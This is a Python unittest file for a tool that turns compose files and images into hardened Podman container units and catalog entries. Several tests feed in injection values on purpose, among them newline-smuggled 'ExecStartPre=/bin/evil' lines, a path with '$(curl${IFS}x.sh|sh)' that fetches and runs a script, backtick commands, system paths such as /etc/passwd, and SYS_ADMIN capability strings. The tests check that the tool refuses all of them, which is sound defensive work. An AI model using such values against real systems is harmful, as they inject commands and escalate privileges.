"""Tests for tools/new-app (port of a private qgen tool). Run: python3 -m unittest discover -s tests/py"""
import hashlib
import importlib.machinery
import importlib.util
import json
import os
import re
import subprocess
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
TOOL = os.path.join(ROOT, "tools", "new-app")
FIX = os.path.join(ROOT, "tests", "fixtures", "new-app")
sys.dont_write_bytecode = True


def load_tool():
    loader = importlib.machinery.SourceFileLoader("new_app", TOOL)
    spec = importlib.util.spec_from_loader("new_app", loader)
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
    return mod


PROF = {"user": "65534", "ro": True, "tmp": ["/tmp"], "caps": [], "mem": "256m", "pids": 100}


def svc(**over):
    s = {"name": "web", "image": "docker.io/library/nginx:1.27@sha256:" + "a" * 64, "entry": None, "cmd": None,
         "vols": [], "env": {}, "health": None, "ports": [], "restart": "always", "user": None, "deps": []}
    s.update(over)
    return s


class RenderSafety(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.m = load_tool()

    def render(self, **over):
        return self.m.render_container("app", svc(**over), PROF, ["app.network"], {}, {}, [], main=True,
                                       port="3000")

    def refused(self, **over):
        try:
            self.render(**over)
        except SystemExit as e:
            return "control character" in str(e) or "{{" in str(e)
        return False

    def test_newline_in_env_is_refused(self):
        self.assertTrue(self.refused(env={"A": "x\nExecStartPre=/bin/evil"}))

    def test_newline_in_command_is_refused(self):
        self.assertTrue(self.refused(cmd=["sh", "-c", "echo hi\nExecStartPre=/bin/evil"]))

    def test_newline_in_healthcheck_is_refused(self):
        self.assertTrue(self.refused(health={"test": ["CMD-SHELL", "true\n[Service]"]}))

    def test_newline_in_port_comment_is_refused(self):
        self.assertTrue(self.refused(ports=["80\nExecStartPre=/bin/evil"]))

    def test_other_control_characters_are_refused(self):
        self.assertTrue(self.refused(env={"A": "x\ry"}))
        self.assertTrue(self.refused(env={"A": "x\x1b[2J"}))

    def test_template_tags_are_refused(self):
        self.assertTrue(self.refused(env={"A": "{{#traefik}}x"}))
        self.assertTrue(self.refused(cmd=["echo", "}}"]))

    def test_percent_and_dollar_in_env_are_escaped(self):
        u = self.render(env={"A": "50% of $HOME"})
        self.assertIn('Environment="A=50%% of $$HOME"', u)

    def test_percent_in_exec_is_escaped(self):
        self.assertIn("Exec=echo 100%%", self.render(cmd=["echo", "100%"]))

    def test_main_gets_template_parts(self):
        u = self.render()
        self.assertIn("{{^traefik}}\nPublishPort={{port}}:3000\n{{/traefik}}", u)
        self.assertIn("PodmanArgs=--memory={{mem}} --pids-limit=100", u)
        self.assertIn("Environment=TZ={{tz}}", u)
        self.assertIn("ContainerName=app", u)

    def test_names_with_slashes_or_dots_are_refused(self):
        for bad in ["../x", "a/b", "a\nb", ".."]:
            with self.assertRaises(SystemExit):
                self.m.check_name(bad, "app")


def run_gen(cat, *extra, env=None):
    e = {**os.environ, "PATH": os.path.join(FIX, "bin") + os.pathsep + os.environ["PATH"], **(env or {})}
    return subprocess.run([sys.executable, TOOL, "gen", "--catalog", cat, *extra], capture_output=True, text=True,
                          env=e)


class Gen(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.cat = os.path.join(self.tmp.name, "catalog")
        self.r = run_gen(self.cat, "--id", "notes", "--compose", os.path.join(FIX, "compose.yml"), "--main", "web",
                         "--port", "8090:3000", "--loosen", "db:user=img,rw")
        self.assertEqual(self.r.returncode, 0, self.r.stderr + self.r.stdout)
        self.dir = os.path.join(self.cat, "notes")

    def tearDown(self):
        self.tmp.cleanup()

    def read(self, name):
        with open(os.path.join(self.dir, name), encoding="utf-8") as f:
            return f.read()

    def test_files(self):
        self.assertEqual(sorted(os.listdir(self.dir)), sorted([
            "app.yaml", "README.md.tmpl", "notes.container", "notes-db.container", "notes.network",
            "notes-int.network", "notes-data.volume", "notes-pgdata.volume"]))

    def test_main_container(self):
        c = self.read("notes.container")
        self.assertIn("ContainerName=notes\n", c)
        self.assertIn("{{^traefik}}\nPublishPort={{port}}:3000\n{{/traefik}}", c)
        self.assertIn("Secret=notes_db_password,type=env,target=DB_PASSWORD", c)
        self.assertIn("Network=notes.network", c)
        self.assertIn("Network=notes-int.network:alias=web", c)
        self.assertIn("After=notes-db.service", c)
        self.assertIn('Environment="APP_TITLE=My 100%% notes"', c)
        self.assertIn("HealthCmd=wget -qO- http://127.0.0.1:3000/health", c)
        digest = hashlib.sha256(subprocess.run([os.path.join(FIX, "bin", "skopeo"), "inspect", "--raw", "x"],
                                               capture_output=True).stdout).hexdigest()
        self.assertIn(f"Image=docker.io/example/notes:2.1.0@sha256:{digest}", c)

    def test_dependency(self):
        d = self.read("notes-db.container")
        self.assertNotIn("PublishPort", d)
        self.assertNotIn("Network=notes.network", d)
        # same compose value as the app's DB_PASSWORD -> one shared secret, so both sides get the same password
        self.assertIn("Secret=notes_db_password,type=env,target=POSTGRES_PASSWORD", d)
        self.assertIn("# ReadOnly off:", d)
        self.assertNotIn("User=", d)
        self.assertNotIn("SYS_ADMIN", d)
        self.assertIn("Internal=true", self.read("notes-int.network"))

    def test_app_yaml(self):
        y = self.read("app.yaml")
        self.assertIn("arch: [amd64, arm64]", y)
        self.assertIn("port: {host: 8090, container: 3000, path: /}", y)
        self.assertIn("{name: db_password, generate: 48}", y)
        self.assertNotIn("postgres_password", y)
        self.assertIn("health: container", y)
        self.assertIn("hidden: true", y)
        # Postgres gets a dump in the nightly backup (raw database files are not a safe copy); its volume is skipped.
        self.assertRegex(y, r"- \{file: notes-db\.pgdump, container: notes-db, command: \"pg_dump -U \S+ -Fc \S+\"\}")
        self.assertIn("skip: [notes-pgdata]", y)

    def test_readme_lists_loosened(self):
        t = self.read("README.md.tmpl")
        self.assertIn("db: user=img,rw", t)

    def test_report(self):
        out = self.r.stdout
        self.assertIn("bind mount ./config:/config NOT carried over", out)
        self.assertIn("cap_add", out)
        self.assertIn("share one secret", out)  # both passwords come from one compose variable

    def test_filled_draft_passes_check_and_renders(self):
        y = self.read("app.yaml")
        y = re.sub(r"^name: .*$", "name: Notes", y, flags=re.M)
        y = re.sub(r"^description: .*$", "description: Notes app for tests.", y, flags=re.M)
        y = re.sub(r"^category: .*$", "category: Productivity", y, flags=re.M)
        y = re.sub(r"^upstream: .*$", "upstream: https://example.org/notes", y, flags=re.M)
        y = re.sub(r"^min_ram_mb: .*$", "min_ram_mb: 256", y, flags=re.M)
        self.assertNotIn("TODO", re.sub(r"#.*", "", y))
        with open(os.path.join(self.dir, "app.yaml"), "w", encoding="utf-8") as f:
            f.write(y)
        r = subprocess.run(["node", os.path.join(ROOT, "tools", "check-catalog.mjs"), "--catalog", self.cat],
                           capture_output=True, text=True, cwd=ROOT)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        vals = os.path.join(self.tmp.name, "v.json")
        with open(vals, "w") as f:
            json.dump({"tz": "UTC", "port": 8090, "mem": "512m"}, f)
        r = subprocess.run(["node", os.path.join(ROOT, "tools", "render-cli.mjs"), "--catalog", self.cat, "--app",
                            "notes", "--values", vals, "--out", os.path.join(self.tmp.name, "out")],
                           capture_output=True, text=True, cwd=ROOT)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_refuses_existing(self):
        r = run_gen(self.cat, "--id", "notes", "--image", "example/x:1", "--port", "8091:80")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("exists", r.stderr)


class GenImage(unittest.TestCase):
    def test_single_image_x86_only(self):
        with tempfile.TemporaryDirectory() as t:
            cat = os.path.join(t, "c")
            r = run_gen(cat, "--id", "solo", "--image", "ghcr.io/example/solo:1.0", "--port", "8092:80",
                        env={"STUB_ARCH2": "s390x"})
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertEqual(sorted(os.listdir(os.path.join(cat, "solo"))),
                             ["README.md.tmpl", "app.yaml", "solo.container", "solo.network"])
            with open(os.path.join(cat, "solo", "app.yaml")) as f:
                self.assertIn("arch: [amd64]", f.read())

    def test_unpinned_tag_refused(self):
        with tempfile.TemporaryDirectory() as t:
            r = run_gen(os.path.join(t, "c"), "--id", "solo", "--image", "example/solo:latest", "--port", "8092:80")
            self.assertNotEqual(r.returncode, 0)
            self.assertIn("version tag", r.stderr)


class ProbeLearning(unittest.TestCase):
    """The probe narrows a failure down to the folder that must be writable, and to the low port."""

    @classmethod
    def setUpClass(cls):
        cls.m = load_tool()

    def test_read_only_mkdir_names_the_parent_folder(self):
        why = 'exited 1: [emerg] mkdir() "/var/cache/nginx/client_temp" failed (30: Read-only file system)'
        self.assertEqual(self.m.learn_paths(why), ["/var/cache/nginx"])

    def test_permission_denied_on_a_file_names_its_folder(self):
        why = 'open() "/var/run/nginx.pid" failed (13: Permission denied)'
        self.assertEqual(self.m.learn_paths(why), ["/var/run"])

    def test_plain_wording_is_understood(self):
        why = "Error: EROFS: read-only file system, open '/app/data/cache.json'"
        self.assertEqual(self.m.learn_paths(why), ["/app/data"])

    def test_top_level_and_unrelated_errors_teach_nothing(self):
        self.assertEqual(self.m.learn_paths('mkdir() "/x" failed (30: Read-only file system)'), [])
        self.assertEqual(self.m.learn_paths("exited 1: connection refused"), [])

    def test_lowest_privileged_port(self):
        self.assertEqual(self.m.low_port({"80/tcp": {}, "443/tcp": {}}), 80)
        self.assertIsNone(self.m.low_port({"8080/tcp": {}}))
        self.assertIsNone(self.m.low_port(None))

    def test_lowport_round_trips_through_loosen(self):
        prof = self.m.parse_loosen("tmp=/tmp+/var/cache/nginx:U,lowport=80")
        self.assertEqual(prof["lowport"], 80)
        full = {**self.m.BASE, **prof}
        self.assertEqual(self.m.loosen_text(full), "tmp=/tmp+/var/cache/nginx:U,lowport=80")
        self.assertIn("--sysctl=net.ipv4.ip_unprivileged_port_start=80", self.m.podman_flags(full))

    def test_lowport_is_written_as_a_sysctl(self):
        prof = {**PROF, "lowport": 80, "tmp": ["/tmp", "/var/cache/nginx:U"]}
        u = self.m.render_container("app", svc(), prof, ["app.network"], {}, {}, [], main=True, port="80")
        self.assertIn("Sysctl=net.ipv4.ip_unprivileged_port_start=80", u)
        self.assertIn("Tmpfs=/var/cache/nginx:U", u)
        self.assertNotIn("AddCapability", u)

    def test_bad_lowport_is_refused(self):
        for bad in ["lowport=0", "lowport=1024", "lowport=x"]:
            with self.assertRaises(SystemExit):
                self.m.parse_loosen(bad)


class ProbeLearningIsSafe(unittest.TestCase):
    """Log text comes from the image under test: it must never become options, shell code or system mounts."""

    @classmethod
    def setUpClass(cls):
        cls.m = load_tool()

    def ro(self, path):
        return self.m.learn_paths(f'mkdir() "{path}" failed (30: Read-only file system)')

    def test_shell_and_option_characters_are_refused(self):
        for bad in ["/a$(curl${IFS}x.sh|sh)/b", "/a,cap=SYS_ADMIN,mem=1g/b", "/a+/b/c", "/a:U/b", "/a{{x}}/b",
                    "/a;b/c", "/a`id`/b", "/a b/c"]:
            self.assertEqual(self.ro(bad), [], bad)

    def test_system_trees_and_dotdot_are_refused(self):
        for bad in ["/etc/passwd", "/proc/kcore", "/sys/x/y", "/dev/shm/x", "/usr/lib/x", "/a/../../usr/x",
                    "/bin/x", "/lib/x/y", "/x"]:
            self.assertEqual(self.ro(bad), [], bad)

    def test_volume_destinations_are_refused(self):
        why = 'mkdir() "/data/db/x" failed (30: Read-only file system)'
        self.assertEqual(self.m.learn_paths(why, avoid=["/data"]), [])
        self.assertEqual(self.m.learn_paths(why, avoid=["/data/db"]), [])
        self.assertEqual(self.m.learn_paths(why, avoid=["/srv"]), ["/data/db"])

    def test_match_does_not_span_joined_log_lines(self):
        self.assertEqual(self.m.learn_paths('EROFS something | other | at "/usr/lib/node/x.js"'), [])

    def test_loosen_refuses_unknown_caps_and_bad_tmp(self):
        for bad in ["cap=SYS_ADMIN", "cap=NET_RAW", "tmp=/tmp+/a;b", "tmp=/etc", "tmp=relative"]:
            with self.assertRaises(SystemExit, msg=bad):
                self.m.parse_loosen(bad)
        self.assertEqual(self.m.parse_loosen("cap=CHOWN,tmp=/tmp+/run:U")["caps"], ["CHOWN"])


if __name__ == "__main__":
    unittest.main()
